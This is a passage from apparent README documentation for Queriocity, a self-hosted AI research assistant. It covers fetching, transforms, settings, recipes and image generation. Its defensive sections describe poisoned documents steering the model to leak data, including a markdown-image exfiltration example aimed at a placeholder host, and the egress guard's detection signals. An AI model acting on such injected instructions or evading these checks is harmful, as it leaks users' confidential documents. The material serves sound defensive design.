other grouping.

### Resource detail and transforms

Click any resource to open it. The detail view shows, top to bottom:

- The **title**, which the ✎ beside it renames — for uploaded files and ingested URLs as much as for
  notes. A file arrives named by whoever made it (`report_final_v3.pdf`) and a URL by its address, and
  neither is reliably descriptive. This name is also the label every retrieval citation carries, so
  renaming makes later answers say what the source actually is. Answers already given keep the name
  they cited at the time, and nothing is re-indexed — the excerpts describe content a rename leaves
  alone.
- **From** — where the resource came from: the full URL for an ingested page, shown as a link, or the
  original filename for an upload. Recorded once at ingest and never edited, so it survives any
  renaming. For a note saved from an answer, **Saved from chat** instead, opening the chat at that
  answer.
- The **summary** generated at ingest by the small model, which also appears in the list —
  what makes a library of two hundred documents readable at a glance. Administrators can turn the
  generation off (Admin > System settings); it is best-effort either way, and a resource whose
  summary failed works normally without one.
- Its **tags**, editable in place, with suggestions: your own tags that fit first, then new ones.
- For a note, its **text**, rendered with citations, `[[links]]` and `#tags` you can tap.
- Its **links** — what it links to and what links to it, *Created from* / *Notes made from this* for
  transforms, and for a note **Suggest links**. See [Links and tags](#links-and-tags).
- **Connections**, the small graph of its explicit neighbourhood.
- Which **spaces and collections** the resource is in.
- **Similar content**, with one-tap links.
- **Transform** (below).
- The **indexed excerpts**, folded away by default: what retrieval actually sees, worth opening
  when a PDF or a YouTube transcript has extracted badly. They overlap by design, so text repeats
  where two excerpts meet.

**Transform** runs a prompt over the resource and offers the result for saving as a new note. Four
built-in operations — *Summarize*, *Key points*, *Open questions*, *Outline* — plus any of your own
[prompt templates](#prompt-templates). The output is shown first and saved only if you keep it, so a
transform that came back wrong costs nothing. The space-level *Summarize resources* button is the
same machinery pointed at every tagged resource at once, saving to a memory instead of a note.

A transformed note keeps its provenance in **two** places, because they reach different readers:

- **In the text** — its title becomes *"Open questions — [source]"* and its first line names the
  source. This is what travels, since a note is often read as a retrieved excerpt with everything
  around it stripped away, and because the note is embedded, the model sees it too. Both are
  editable like the rest of the note.
- **In the detail view** — *Created from* on the new note and *Notes made from this* on the source,
  as chips you can click through in either direction. Deleting the source clears the link and leaves
  the note itself alone; a note is your text and outlives what prompted it.

Every transform is also told to open with one sentence naming what the source is about. *Open
questions* in particular used to produce a bare list of questions that read as nonsense once
separated from the document they were asked of.

### Changing the embedding model

Changing `EMBED_DIMENSIONS`, `EMBED_MODEL` or `EMBED_DOCUMENT_PREFIX` invalidates every stored
vector, and nothing else. The chunk *text* is
held in the database beside each vector, and chunk boundaries follow the file type rather than the
model — so recovery is re-embedding what is already stored. No resource is deleted, nothing is
re-chunked, and nothing has to be uploaded again. Space tags, notes derived from a resource, and the
citations pointing at each chunk all survive unchanged.

The rebuild runs in the background at the next start, over both the resource library and the chat
history index, logging its progress as `[reembed] resource: 400/2000`. Until it finishes, retrieval
returns whatever has been rebuilt so far — degraded, never wrong. A failure part-way leaves the rest
for the following start rather than losing anything.

Because nothing is destroyed, `ALLOW_EMBED_RESET` is obsolete: it is no longer read, and a dimension
change no longer refuses to start. If your embedding model reports a different dimension than you
configured, the startup config check says so.

A new model usually also needs new prefixes and recalibrated similarity thresholds — see
[configuration.md](configuration.md) for both, with measured values for specific models.

---

## URL fetching

There are two ways page content reaches the model, and they share the same fetching and budgeting logic below:
- **Pasted URLs** — when a message contains a URL, Queriocity fetches the full page content server-side and injects it into the conversation before the model runs, no copy-paste needed.
- **The `fetch_url` tool** — the model can also fetch URLs autonomously mid-research, e.g. to read a search result in full, or to follow up on a URL mentioned in conversation.

- **Static fetch first** — a lightweight HTTP request strips scripts, styles, and navigation elements to extract readable text. Fast and proxy-friendly.
- **Playwright fallback** — if the static fetch returns too little content (JS-rendered pages, login walls that redirect), a headless Chromium instance renders the page and extracts `innerText`.
- **Pagination** — for pasted URLs, up to `FETCH_MAX_PAGES` pages are fetched automatically by appending `?page=2`, `?page=3`, etc. Stops on error, short content, duplicate content, or when two consecutive pages have the same length (e.g. file-listing pagination with identical structure). Overridable per-instance in Admin → Settings. The `fetch_url` tool fetches one page per call; the model can call it again with its own `?page=2` if it needs more, subject to the per-turn budget below.
- **Raw scrape ceiling** — each single fetch (one page) is capped at `FETCH_MAX_CHARS` chars (default 100 000) of extracted text before it's cached. This only bounds how much is scraped and kept in memory — it does *not* by itself limit what reaches the model; see the next two limits for that. It must stay ≥ `FETCH_MAX_URL_CONTEXT_CHARS` (below) or it silently clips content before the context cap or summarizer ever run; a startup warning is logged if misconfigured.
- **Per-URL context cap** — before a page's content is injected into the model's context, it's capped at a share of the running model's input budget (default 25%) and at a ceiling, `FETCH_MAX_URL_CONTEXT_CHARS` (default 40 000 chars), but never below 8 000 chars; applied identically whether the URL was pasted by the user or fetched by the model's own `fetch_url` tool. Both are set in Admin → Settings under *Context use*; the ceiling is validated against `FETCH_MAX_CHARS` so it can't be raised past the scrape ceiling. If the *Summarize oversized URL content* admin setting is enabled, content over the cap is compressed by the small model in serial chunks (`FETCH_SUMMARIZE_MAX_CHUNKS`, default 6) instead of being hard-truncated — but only when the page is at least 3× the cap. Below that, a summary would be a paraphrase rather than a compression, so truncation is used and the reason is logged. Each chunk's output is bounded by `maxOutputTokens`, and the joined result is clamped to the cap. A page longer than `FETCH_SUMMARIZE_MAX_CHUNKS` chunks can cover is only partly read; the summary then carries an explicit note saying how much went unread, so the model does not treat an unread section as an absent one.
- **Per-turn cumulative budget** — `fetch_url` and `web_search` calls made by the model during one research turn draw from a single shared budget, derived from `CONTEXT_TOKEN_LIMIT` (roughly 80% of the model's real context window, minus what the system prompt and conversation history already use). A fixed fraction of that budget (`TOOL_BUDGET_RESERVE_FRACTION`, default 30%) is reserved for this pool *before* conversation history is trimmed, so a long conversation can never leave the tools with no room to work. Every call consumes from the pool as it goes; once it's nearly exhausted, further `fetch_url`/`web_search` calls are refused and the model is told to answer with what it already has instead of erroring. This is what actually protects against context overflow once an agentic research turn is underway — a `thorough`-mode run can call these tools many times across several steps, and this cap holds regardless of how high `FETCH_MAX_CHARS` is set for scraping purposes.
- **History compaction** — when conversation history must be trimmed to make room (for the tool budget above), the oldest messages are dropped by default. If the *Compress dropped history* admin setting is enabled, they're summarized by the small model and folded into the system prompt instead, preserving continuity at the cost of an extra LLM call. The summary is stored per chat and each turn only folds in the newly dropped messages (no call at all when nothing new was dropped); a change among the summarised messages — a deleted turn, a pin or unpin — rebuilds it from scratch. Only applies to balanced/thorough research turns. [Pinned messages](#long-chats-context-and-pinning) are never dropped or summarised.
- **Blocked targets** — fetches are restricted to `http`/`https`, and the hostname is resolved and rejected if it points at a loopback, private (RFC1918/CGNAT), link-local (including the `169.254.169.254` cloud-metadata address) or otherwise internal address. The check runs on the original URL *and* on every redirect hop, so a public URL cannot bounce a fetch onto your LAN. This matters because the model can be talked into fetching a link it read in a page or a search result — without the guard, a planted URL reaches your Ollama, SearXNG or LiteLLM instance. A refusal comes back to the model as `Error fetching <url>: <reason>`. To fetch internal pages deliberately (an intranet wiki, say), set `FETCH_ALLOW_PRIVATE_HOSTS=true`; a warning is logged at startup while it is on.
- **Timeout** — each attempt is capped at `FETCH_TIMEOUT_MS` (default 10 s), applied separately to the static fetch and to the Playwright render, so an unreachable page costs at most roughly double that before the model is told it failed.
- **Cache** — fetched URLs are cached for 5 minutes so the model does not re-fetch during the same session.
- **Privacy** — by default requests originate from the server's IP. Set `FETCH_PROXY_URL` to route all fetches through an HTTP or SOCKS5 proxy (e.g. [Privoxy](https://www.privoxy.org/) → Tor). Prefer an HTTP proxy: with SOCKS5 every page is loaded in Chromium, which is slower, and YouTube transcripts are not available. Hostnames are still looked up locally first, for the *Blocked targets* check.

---

## Preventing data exfiltration

Once the assistant has read a document you gave it, anything it can send outwards is a way for that
document to leave. This is not only a question of trusting the model: a document or a web page can
*contain instructions*, and an instruction-following model will follow them. Assume the content the
model reads is hostile — a poisoned PDF is far likelier than a maliciously trained model, and both
produce the same behaviour.

### Three levels of protection

| Level | What can leave your network | What protects it |
|---|---|---|
| **0 — a cloud model picked** | The whole prompt, documents included, goes to the provider | Your choice: the cloud warning, its one-time confirmation, and budgets |
| **1 — local models (the default)** | Search queries and fetched URLs, which may carry words from your documents | The egress guard below: *detection*, which asks before a suspicious request — and can be fooled |
| **2 — locked** (padlock on a space or chat, eye on confidential content) | Nothing from the chat | *Capability removal*: no web search, URL fetching, image generation, cloud models or writes to shared memory — the routes out do not exist, so nothing has to be judged |

Level 0 trusts the provider, level 1 trusts detection, level 2 trusts nothing to judge. Level 2 covers
both a careless search query and a model deliberately trying to smuggle data out (a poisoned
document's instructions, say), because the model has nothing to send it with.

Level 1 is a habit rather than a label: a document stays on local models only as long as no one picks a
cloud model for that chat. For anything that must not leave, use level 2:
[locked spaces](#locked-spaces) and [confidential collections and resources](#confidential-collections-and-resources).

**Level 2's edges, so its promise is not overstated:**

- **A link you click.** Images cannot leak (channel 1 below), but a link in an answer could carry data
  in its address if you open it.
- **Trusted search.** With `SPEJAREN_TRUSTED=true`, locked chats may still search your own spejaren
  index. The queries reach only that server.
- **The model, embedding and reranker servers** see every document, from upload onwards, before any lock
  applies. That is the point of running them locally; startup warns when one is not.
- **Confidential is a read rule, not encryption.** The text on disk and in backups is like any other.

What a locked chat does not do: it is offered no `save_to_memory` outside a locked space, and no
`save_user_fact`; its turns are not indexed into an unlocked space's history; and *Suggest from chats*
(user memory) skips locked chats. Every chat reads user memory and a space's memory, so a fact written
there would carry what the chat read out of the lock.

### Outbound channels

There are three outbound channels, and they are not equally dangerous.

**1. Images in the answer — closed.** An answer containing `![](https://somewhere/x?d=…)` is
rendered as an ordinary image, so the browser fetches it the moment the answer appears: no tool
call, nothing in the activity log, and no server-side check involved. The
`Content-Security-Policy` set by the app restricts images to Queriocity's own origin, which closes
this off completely. Override with `CONTENT_SECURITY_POLICY` only if you know you need remote
images, and understand that you are reopening this when you do.

**2. `fetch_url`, and 3. `web_search`** — mitigated, not closed. Both send text the model chooses to
a destination the model chooses. Note that the loopback/private-address blocking described above is
a *different* protection: it stops fetches reaching inward, onto your LAN. It has nothing to say
about a request going outward to a public host with your document's contents in the query string.

`EGRESS_GUARD` scores each outbound request for signs of carrying data rather than asking for it:

- an unbroken 32-character run mixing letters and digits — what an encoder emits, and what written
  language never contains
- heavy percent-encoding, or a URL far longer than the task needs
- a destination host that appeared in no search result and in nothing you wrote, a bare IP, or a
  hostname label long enough to be the payload itself
- **terms from your own documents that you never mentioned** — the sharpest signal, because it asks
  whether document content is leaving rather than guessing at the shape of a payload

Above a threshold you are asked before the request is sent, with the full target shown. Declining is
the default: the prompt refuses on its own after `EGRESS_APPROVAL_TIMEOUT_MS` (60 s), and also if you
close the tab or stop the run. Monitors run with nobody watching, so a flagged request there is
refused outright rather than waiting.

**When it will ask you and needn't have.** Looking up a term found in one of your documents is both
a completely normal request and exactly what exfiltrating that term looks like — the guard cannot
tell them apart. So "what does *this* mean?" about something you just read, where you did not type
the term yourself, is the case most likely to prompt unnecessarily. Approving is the right answer
there; it is asking because the request is genuinely ambiguous, not because it has spotted an
attack. The same goes for a URL the model guessed rather than took from a search result.

**What this does not do.** Every signal keys on how a payload *looks*, so a patient attacker can
leak a little at a time in ordinary-looking words and score nothing. Treat a clean run as "nothing
obvious was spotted", never as proof nothing left. If a document genuinely must not leave the
machine, use a **locked space** (below) rather than relying on this.

Run `EGRESS_GUARD=log` first if you want to see what would have been flagged against your own usage
before letting it act; `off` disables the checks.

### Locked spaces

Everything above is *detection* — it inspects each outbound request and judges it. A locked space is
a *capability* control instead: `web_search` and `fetch_url` are never offered to the model, pasted
URLs are not fetched, and image generation is refused. There is no request to judge, so there is
nothing to tune and nothing to get wrong.

**One opt-in exception.** With `SPEJAREN_TRUSTED=true`, `web_search` stays available in locked spaces
but searches only your own [spejaren](#spejaren-small-web-index) instance — never SearXNG or the
keyed API — and `fetch_url` stays absent. Admins can change which providers are trusted under
**Admin → Search**; only the trusted ones are ever queried from a locked space. The queries the model writes, which can be derived from
your document, then reach spejaren and its search log. Set it only when spejaren runs on
infrastructure you trust as much as the model server.

Lock a space with the padlock beside its name in the sidebar. Every chat in it shows a lock, and the
chat itself carries a banner for as long as it is open.

**To analyse a sensitive document safely:**

1. **Create a space and lock it first**, before putting anything in it.
2. **Start a new chat inside that space.**
3. **Attach the document to that chat**, using the paperclip.

Step 3 matters as much as the others. A file added to your **library** is searchable from *every*
chat you own — including online ones in other spaces, and any chat where you tick a
[collection](#collections) that holds it, which need not be in a space at all. Locking a space
afterwards does not retract it. A chat attachment is ephemeral and never enters the library, so it
exists only in the locked conversation. To keep a document in the library, mark it or its collection
confidential instead — see below.

**Locking is close to one-way, by design.** While a space is empty you can unlock it freely. Once it
holds a chat or a memory you cannot, because unlocking would hand web access to everything gathered
under the promise that there was none. The same reasoning closes the other ways out, and all four
are enforced on the server, not just hidden in the interface:

- A chat in a locked space can only be moved to another locked space — not to an unlocked one, and
  not out to no space at all.
- Deleting a locked space **deletes its chats**, rather than releasing them as ordinary unlocked
  chats. You are warned before this happens.
- Monitors cannot be attached to a locked space, since a monitor is a scheduled web search.

### Confidential collections and resources

Two words for two things. **Locked** is about *where* content may be read: a locked space or chat has
no web search, URL fetching or image generation, and uses local models only. **Confidential** is about
*content*: a confidential document may only be read in a locked chat.

Mark a collection confidential with the eye icon on its row, or a single resource with **Confidential**
on its page. A resource in a confidential collection is confidential too. Confidential resources show an
eye-off icon in the list, whichever way they got it.

- **Using a confidential collection or note locks the chat, after asking.** Picking a confidential
  collection, attaching a confidential note or opening one with *Analyze in chat* asks first, because
  the chat then stays locked for good: its history holds what it read. A cloud model pick falls back to
  the default local model. The chat's banner names what locked it. A locked chat in an unlocked space
  does not write to that space's memory or history index, which the space's other chats read.
- **Unlocked chats leave confidential documents out**: library search, notes-first, the space's own
  documents and picked collections alike. The footer says how many were left out, so a missing document
  has an explanation.
- **One rule per word.** Locked spaces and chats stay locked; whether something is confidential can
  be changed at any time. Removing the mark releases nothing already read: the chats that read it stay
  locked.

**The limit worth knowing.** A locked space removes the model's tools; it does not change where the
model runs. If `CHAT_BASE_URL` (or `EMBED_BASE_URL` / `RERANK_BASE_URL`) points at a hosted API, your
document is sent there in the very first request, before any tool could exist. Queriocity warns at
startup when those endpoints are not local. For a document that must not leave your machine at all,
the model server has to be on it.

**Nor does it change what can read your screen.** A locked chat controls what the server sends out.
It does not control the device showing the answer. AI assistants built into the operating system
(Gemini on Android and ChromeOS, Siri's Onscreen Awareness, Windows Recall) can read what is on
screen. AI features built into the browser (Gemini in Chrome, Copilot in Edge), and AI extensions
you have installed, can read the page itself. A web page cannot block either: browsers offer no
equivalent of an app's screenshot protection. For confidential work:
- Turn off the assistant's screen access on the device.
- Use a browser profile with no AI extensions.
- On Windows, use a private window, which Recall skips in supported browsers.
- Turn on **Settings → Hide locked chats when away**. It covers a locked chat with a blank screen
  whenever the window is hidden or loses focus. That keeps it out of screenshots and app-switcher
  previews, and away from assistants opened over another window. It does not stop the browser's own
  AI or extensions, which read the page itself.

---

## Prompt templates

Click the **template icon** (grid icon) in the chat input bar to open the template picker. Templates assemble a structured prompt from a short form — no need to craft the wording yourself. Each template also sets the suggested research mode automatically.

| Template | Suggested mode | Description |
|---|---|---|
| Research deep-dive | Thorough | Structured report on a topic from a specific angle |
| Compare & Analyze | Balanced | Side-by-side comparison with a recommendation |
| Explain / Teach | Flash | Concept explanation tailored to a chosen audience |
| Latest news on | Balanced | Current developments on a topic with implications |
| Draw / Illustrate | Image | Image generation with style, lighting, and quality controls (requires `IMAGE_BASE_URL`) |

Fill in the required fields (marked `*`), adjust optional ones, and click **Use template** to populate the chat input. You can edit the assembled text before sending.

Custom templates you create in [Prompt Studio](#prompt-studio) appear below the built-in ones under a **Custom** heading.

### Prompt Studio

Prompt Studio is a built-in editor for creating and iterating on your own prompt templates. Access it from the **"Create custom template"** button at the bottom of the template picker.

**Workflow:**

1. Write a prompt in the editor. Use `{{placeholder}}` syntax to mark variable parts — e.g. `Explain {{concept}} to a {{audience}} in under {{words}} words.`
2. The Studio automatically detects your placeholders and shows a **Test values** panel with one input per field.
3. Fill in test values (or leave them blank — unfilled placeholders default to the field name so the run still makes sense), pick a mode, and click **▶ Run** to see the output stream in.
4. Iterate: edit the prompt, adjust values, run again.
5. When satisfied, give the template a name and click **Save template**.

Saved templates appear in the template picker under **Custom**. Each card has always-visible **Edit** (pencil) and **Delete** (trash) buttons. Delete asks for confirmation first, as every destructive action in the app does. Editing re-opens Prompt Studio pre-filled with the existing template.

Templates are stored per user in the database and persist across sessions.

**Recipes.** The Studio's *Recipe (optional)* section turns a template into a recipe — the app's take on agent "skills", without scripts:

- **Instructions typed in the recipe:** short rules ("British spelling, at most two pages"), up to 4000 characters. Your own words, so there is nothing to review; they come before the notes.
- **Instruction notes** (up to 3): a style guide or a procedure. They go into the system prompt as instructions, ahead of *About you* and space memory where they conflict. A note acts as an instruction **only** through a recipe you picked — a note retrieval returns stays data, so a bad or injected note cannot steer answers.
- **Examples** (up to 2): resources whose *form* to imitate — structure, tone, length, citation habits — never their facts. Each gets a share of the answering model's room; a long one is cut to its opening, where its form shows. In thorough mode only the writer sees them, not the researcher.
- **Collections to read**, with a read mode and, for Explore, *Also search the web*.

Picking a recipe fills the message box like any template, applies its settings, and puts a **Recipe: name** chip above the message box. Every message of that chat carries the recipe until you remove the chip; a new or other chat starts without it. Notes are referenced by id, so editing the style note changes the next answer. An instruction note you haven't reviewed (see *Authorship and review*) shows a warning beside the chip, without blocking. A confidential note or example locks the chat, as attaching it would. **▶ Run** in the Studio tries the whole recipe before it is saved; recipe cards in the picker carry a *recipe* badge.

**A recipe in a collection's style.** On a collection's page, **Create recipe** opens a new chat that reads every document (Whole collection) with a prompt asking for their shared style as a guide: structure, length, tone, terminology, how sources are cited. Check and send it, then save the answer as a note — it is offered the title *Style: collection* and marked model-written. Review it, then on the note's page choose **New recipe with this note**: a new template opens with the note as its instructions. Add one or two of the documents as examples, write the prompt (e.g. `Write a report on {{topic}}.`), and save. The button is on every note, so a style guide you wrote yourself, or a procedure saved from any chat, works the same way.

---

## Settings

Open **Settings** from the bottom of the sidebar. Settings are saved per user.

| Setting | Description |
|---|---|
| **Custom system prompt** | Text appended to the assistant's instructions on every request. Use it to set a persona, preferred language, citation style, or standing instructions. |
| **Show search process** | Display search queries and result snippets in a collapsed block before the answer. Toggleable separately for Balanced and Thorough modes. |
| **Model thinking** | Use the `THINKING_MODEL` for the researcher phase in Thorough mode. Requires a reasoning-capable model (e.g. Qwen3). Falls back to the chat model if `THINKING_MODEL` is not configured. |
| **Space RAG** | When chatting in a space, retrieve relevant past messages and document excerpts semantically on top of the fixed memory block. |
| **Chat RAG** | When chatting outside a space, automatically retrieve relevant excerpts from your uploaded file library and inject them as context. Not when collections are picked: they are the documents asked about, and the same passages would arrive twice. |
| **Query suggestions** | Show AI-generated query completions as you type in the chat input (debounced, min 8 characters). Powered by the flash model. Disable on slow setups or if the extra latency is distracting. |
| **Follow-up suggestions** | Show up to three suggested follow-up questions as chips under a finished answer. Powered by the flash model, one call per answer. Disabling it skips the call entirely. |
| **Image labelling** | On by default. Adds a visible "AI-generated" caption bar beneath images saved with the **Download PNG** link. Machine-readable provenance metadata is embedded either way; the caption is what survives a site that strips metadata on upload. Note that the download link always re-encodes, which drops the diffusion server's prompt metadata — right-click if you want the file exactly as stored. See [AI transparency](#ai-transparency-eu-ai-act-article-50). |
| **About you** | Off by default. Keeps a short list of facts about you that apply in *every* chat, space or not, and lets you build it by hand or from a reviewed scan of your recent chats. See [Memory about you](#memory-about-you). |
| **Language** | Interface language, with a flag selector. Also offered on the sign-up form, so a new account starts in the right language. Signed out, the login page follows your browser's language (or your last choice on this device). This changes the interface only — the assistant still answers in whatever language you write in. See [Languages](#languages). |
| **Font size** | UI font size: Small (15 px), Normal (17 px), Large (19 px), XL (21 px). Sizes scale up automatically on narrow viewports. |
| **Theme** | Dark (default), Light, or E-ink: black on white with no animations, for e-paper readers such as Boox. Colour stays only where it carries meaning (graph topics, mode badges, errors), in strong hues that read as tints on a colour panel and distinct greys on a mono one. Remembered in the browser too, so the sign-in screen uses it. |
| **Timezone** | IANA timezone (e.g. `Europe/Stockholm`) used when scheduling monitors at a specific hour of the day. Defaults to server time (UTC in Docker) if not set. |
| **Export** | Pick a format and **Download (.zip)**: *Obsidian vault* (your notes and resources), or *Open Knowledge Format* for an [OKF v0.2](https://github.com/GoogleCloudPlatform/knowledge-catalog/tree/main/okf) bundle for AI agents instead: the same files with OKF frontmatter (`type` Note / Document / Web page, `title`, `description` from the summary, `resource` for a page's URL, `sources` keyed by citation marker, `generated` and `verified` from a note's authorship and review — `generated.at` is the last change to the text: for a model's note the last time its text was replaced, for your own notes the last save, so renaming or retagging one counts too — `edited` — an extension key, which OKF allows — when you changed a model's note, `status`), bundle-absolute markdown links in place of `[[wikilinks]]`, citations as footnotes (`[^1]`), and an `index.md` in every folder (the root one carries `okf_version`). Obsidian opens it but follows the links less well. In either format, tick *Also include every chat and the images generated in them* for a full export: `Chats/` holds one markdown file per chat (each turn under *You* / *Assistant*, sources listed), `Images/` the generated images they show, and a note's *saved from chat* links to its chat file (in OKF, each chat file has `type: Chat` and is listed in `Chats/index.md`). The app keeps only the text of uploads, not the original files. One markdown file per item named by its title, so `[[links]]` resolve (titles with characters a file name can't hold are renamed, links rewritten to match and the original kept as an alias); `Notes/` and `Resources/` folders; tags, spaces and collections, dates, source URL, "made from" and the chat a note was saved from in YAML frontmatter. Uploaded files and pages are included as their extracted text. |
| **Password** | Change your password. Requires the current one; the new one needs 8+ characters with upper and lower case, a digit and a symbol. Changing it signs out your other devices but keeps the current session. |

### Languages

English and Swedish ship in the box. The interface language is a per-user setting; the assistant's
answer language is not affected by it — the prompts tell the model to reply in whatever language the
question was asked in, so a Swedish question gets a Swedish answer regardless of this setting.

Where the language comes from, in order: the signed-in user's setting, then `localStorage`, then the
browser's `Accept-Language` list, then English.

**Adding a language** is two edits and no new dependency:

1. Copy `src/shared/i18n/en.ts` to `src/shared/i18n/<code>.ts`, rename the export, type it as
   `Catalog`, and translate the values. English is the source of truth: `bun run typecheck` lists
   every key the new file is missing and every key it has that English no longer does.
2. Add a row to `LANGUAGES` in `src/shared/i18n/index.ts`:

   ```ts
   { code: 'de', label: 'Deutsch', flag: '🇩🇪' },
   ```

   The selector, the settings schema and the browser-language matching all read that list, so
   nothing else needs changing.

Then `bun run check`. Three tests cover what the compiler cannot:

| Test | What it catches |
|---|---|
| `src/shared/i18n/i18n.test.ts` | A catalog whose key set has drifted from English's, a renamed placeholder (`{count}` → `{antal}` typechecks fine and then prints raw braces), an empty string, and an error code with no `error.<code>` entry. |
| `src/client/src/lib/templates-i18n.test.ts` | A built-in prompt template whose name, description, field label, placeholder or select option has no catalog key — that copy is looked up by template id at runtime, so the compiler cannot check it. |
| `src/client/src/untranslated-strings.test.ts` | Text never turned into a key at all: bare JSX text, `<option>` children, copy parked in a data array, and the three attributes a person reads (`title`, `placeholder`, `aria-label`). |

Counted strings use `{ one, other }` and are selected with `Intl.PluralRules`, so a language with
different plural rules does not need code — just both forms.

Select options are shown translated but **submitted in English**: a template's `assemble()` builds
the model's prompt from the option value, so `structured report` must reach the model unchanged
even when the dropdown reads *strukturerad rapport*. Only the label is translated; the value is not.

Left in English deliberately: the admin panel, and the news-feed catalogue (source names, regions
and ownership labels are data from the feed list). API errors are translated where the route sends
a stable code (see `src/shared/error-codes.ts`); the rest fall back to the server's English text.
The PWA manifest description and the `<meta name="description">` in `index.html` are baked in at
build time and cannot follow the reader's language — they match the English `app.tagline`.

---

## In-app guide

Most of what is on this page is also in the app, shorter. **Guide**, above Settings at the bottom of
the sidebar, opens a panel of thirteen topics — one per feature — that can be read in any order and
searched. Each topic that has somewhere to go ends with a button that takes you there.

The same guide is reachable from where a question actually arises: the ⓘ beside a view's heading
folds open a sentence about that view and links on to the matching topic. New accounts meet it a
third way, on the empty chat screen, alongside three example questions that send when clicked.

The guide is deliberately the *short* version and lives in `src/shared/guide/`, one catalog per
language and typed so a missing translation fails the build. This README stays the reference: when
the two disagree about detail, this one is right.

## Image generation

When `IMAGE_BASE_URL` is configured, Queriocity gains a dedicated **Image** mode for generating and editing images using a local diffusion server. The model has three tools:

- **`web_search`** — automatically researches specialized or unfamiliar subjects before generating, so the image prompt can be enriched with accurate visual context
- **`generate_image`** — creates a new image from a text description
- **`edit_image`** — modifies a previously generated image based on a new description

The model decides whether to search first based on topic familiarity. If it does, a one-sentence summary of what was learned appears above the image, and the pages it consulted are listed as sources under the answer — the same list the other modes produce, so you can check what shaped the prompt. Tool orchestration always runs on `CHAT_MODEL` — `FLASH_MODEL=small` does not apply here, because choosing sizes, step counts and edit strengths reliably needs the larger model. Blocked search engines are reported the same way as in the other modes, and image-mode searches draw on the same `SEARCH_API_MAX_PER_REQUEST` fallback budget.

### Usage

Select **Image** mode and describe what you want:

> *"Draw a mountain landscape at sunset"*
> *"Generate a portrait of a robot reading a book, high quality"*
> *"Make it raining"* — (edits the most recently generated image)

The model calls the appropriate tool automatically. While the image is being generated, a **"Generating image…"** or **"Editing image…"** status indicator is shown. When done, the image is displayed inline with a **Download PNG** link and an **AI-generated** badge.

Every generated image carries machine-readable provenance metadata — IPTC `DigitalSourceType` plus
the name of the model that produced it — and downloads optionally get a visible caption bar. See
[AI transparency](#ai-transparency-eu-ai-act-article-50) for what that is and why it is there.

### Quality hints

The model maps quality keywords to inference step counts:

| Hint in your message | Steps | Override |
|---|---|---|
| *draft*, *quick*, *fast* | 8 | `IMAGE_STEPS_DRAFT` |
| *(none / default)* | 16 | `IMAGE_STEPS_BALANCED` |
| *high quality*, *detailed*, *best* | 24 | `IMAGE_STEPS_HIGH` |

**These require `IMAGE_API=sdapi`.** The OpenAI image schema has no step-count field, so a server
implementing it faithfully discards the value and renders at its own default — silently, with a
normal-looking image coming back. If image mode is on and `IMAGE_API` is left at `openai`, the
startup log warns about exactly this.

**The defaults suit a guidance-distilled FLUX-class model and are almost certainly wrong for
yours.** Step counts are a property of the model, not of this app: a timestep-distilled model
(schnell, turbo, LCM) is finished in a handful of steps, while an SD1.5-era one still wants 25+.
Find your own numbers by rendering one prompt at a fixed seed across a range and stopping where the
improvement does, then set the three variables.

The values live only on the server, which is why the Draw template's quality dropdown says
"balanced" rather than naming a step count — a number in the UI would go stale the moment the
environment changed.

You can also request a specific resolution: *"512×512"*, *"1024×576"*, etc.

### Negative prompts

Anything you ask to keep out of an image — *"no text"*, *"avoid blurry"*, or the Draw template's
**Avoid** field — is sent as a proper negative prompt under `sdapi`, which is how diffusion models
are meant to receive exclusions. Stating them inside the prompt works poorly: the model has no
reliable way to represent negation, so "no text" can just as easily produce text.

Under `openai` there is no field for it, so the exclusions are appended to the prompt as
*"Avoid: …"* — the behaviour before this existed, kept rather than dropped.

### Editing an image

`edit_image` redraws part of an existing image, governed by **strength**: 0.3–0.45 alters or removes
a small object, 0.5–0.65 recolours the main subject or changes style and lighting, 0.8 and up
reimagines it. The model picks a value from how much your request asks to change, so *"make the wolf
grey"* should not repaint the street behind it.

An edit **inherits the settings of the image it is editing** — quality tier, exclusions and seed —
because a follow-up like *"make the fur blue"* restates none of them. Reusing the source's seed also
keeps the result closer to the original: the seed chooses the noise layered onto the source, and the
noise it was built from disturbs it least. Anything you state in the request still wins, and
retrying an answer deliberately picks a new seed so you get a different attempt rather than the same
image back.

**Recolouring needs more strength than it sounds like.** A low-strength pass keeps the source pixels
in play, so the original hue bleeds through and you get a half-changed result — a red wolf with some
blue in it rather than a blue one. Ask for a stronger change, or name a strength outright
(*"redo it at strength 0.6"*), if a colour swap comes back partial.

A wrinkle worth knowing if you set steps by hand: a diffusion server runs `steps × strength` real
denoising steps on an edit, so a light change at the draft tier would run one or two and come back
rough. Queriocity scales the requested steps up by `1 / strength` so the *effective* count matches
the tier you configured. This costs nothing — the work performed is unchanged — and the number in
the server log is therefore higher than the tier for any edit below full strength.

### Seeds

Each render gets a fresh random seed, so asking for the same thing twice gives two different
images. Name a seed — *"use seed 12345"* — to make a render reproducible, which is what makes
controlled iteration possible: pin the seed, change one thing in the prompt, and the difference you
see is the change you made. The Draw template has a **Seed** field for the same purpose; leave it
blank for a new image each time.

Like step counts, this requires `IMAGE_API=sdapi` — the OpenAI schema has no seed field either.

The seed is sent explicitly rather than left for the diffusion server to choose, because servers
disagree about what an unset seed means — stable-diffusion.cpp substitutes a constant, which made
every render of a given prompt identical. The seed used is written to the server log, and to the
image's own `parameters` metadata by most diffusion servers (visible with `exiftool`, though note
that downloading through the **Download PNG** link strips it — see
[AI transparency](#ai-transparency-eu-ai-act-article-50)).

### Image storage

Generated images are stored on the server (per user) and served via `/images/<user-id>/<filename>.png`. They are tied to the conversation and deleted when the chat is deleted.

### Requirements

A diffusion server is required, in one of two dialects selected by `IMAGE_API`:

| `IMAGE_API` | Endpoints | Steps & seed |
|---|---|---|
| `openai` (default) | `/v1/images/generations`, `/v1/images/edits` | **Ignored** — not in the OpenAI schema |
| `sdapi` | `/sdapi/v1/txt2img`, `/sdapi/v1/img2img` | Honoured, plus a real `negative_prompt` and `cfg_scale` |

[ComfyUI](https://github.com/comfyanonymous/ComfyUI) with the openai-compatible API works on
`openai`. [A1111](https://github.com/AUTOMATIC1111/stable-diffusion-webui) with `--api`, and
stable-diffusion.cpp's server, expose `/sdapi` and should use `sdapi` — otherwise quality tiers and
seeds are quietly discarded. If unsure, try `sdapi` first and fall back to `openai` if the
endpoints 404.

Set `IMAGE_BASE_URL` in your environment to enable the feature (see [Environment variables](#environment-variables)).

---

## Spaces

**Spaces** group related chats together. Each space has:

- A persistent **memory store** — facts extracted from conversations, injected into future system prompts
- A **chat history index** — full message content embedded for semantic retrieval
- **Tagged files** — library documents linked to the space for contextual retrieval
